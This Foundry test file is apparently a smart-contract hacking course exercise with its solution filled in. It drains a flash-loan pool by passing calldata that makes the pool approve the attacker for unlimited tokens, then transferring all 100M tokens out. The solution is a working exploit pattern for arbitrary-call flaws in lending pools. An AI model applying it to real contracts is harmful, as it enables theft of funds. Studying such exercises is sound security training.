// SCH Course Copyright Policy (C): DO-NOT-SHARE-WITH-ANYONE
// https://smartcontractshacking.com/#copyright-policy
pragma solidity ^0.8.13;

import "forge-std/Test.sol";
import "forge-std/Vm.sol";
import "forge-std/console.sol";
import "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import "../../src/flash-loan-attacks-1/Pool.sol";
import "../../src/flash-loan-attacks-1/Token.sol";

contract TestFLA1 is Test {

    address deployer = makeAddr("deployer");
    address attacker = makeAddr("attacker");
    uint256 constant POOL_TOKENS = 100_000_000 ether; // 100M pool tokens
    Token token;
    Pool pool;

    function setUp() public {
        /** SETUP EXERCISE - DON'T CHANGE ANYTHING HERE */

		// Deploy token & pool
        vm.startPrank(deployer);
        token = new Token();
        pool = new Pool(address(token));

		// Transfer tokens to pool
        token.transfer(address(pool), POOL_TOKENS);

		// Pool should have 100M, attacker should have 0 tokens
        assertEq(token.balanceOf(address(pool)), POOL_TOKENS);
        assertEq(token.balanceOf(attacker), 0);
    }

    function testFlashLoanAttack() public {
        /** CODE YOUR SOLUTION HERE */
        vm.startPrank(attacker);
        // Crafting the data to call approve function on the token contract
        bytes memory data = abi.encodeWithSignature("approve(address,uint256)", address(attacker), type(uint256).max);

        // Requesting a flash loan of 0 tokens to execute the approve call
        pool.requestFlashLoan(0, attacker, address(token), data);

        bytes memory data1 = abi.encodeWithSignature("transferFrom(address,address,uint256)", address(pool), attacker, 0);

        // Requesting a flash loan of 0 tokens to execute the approve call
        pool.requestFlashLoan(0, attacker, address(token), data1);

        token.transferFrom(address(pool), attacker, POOL_TOKENS);

        /** SUCCESS CONDITIONS */

		// Attacker successfully stole all tokens form the pool
        assertEq(token.balanceOf(address(pool)), 0);
        assertEq(token.balanceOf(attacker), POOL_TOKENS);
    }
}
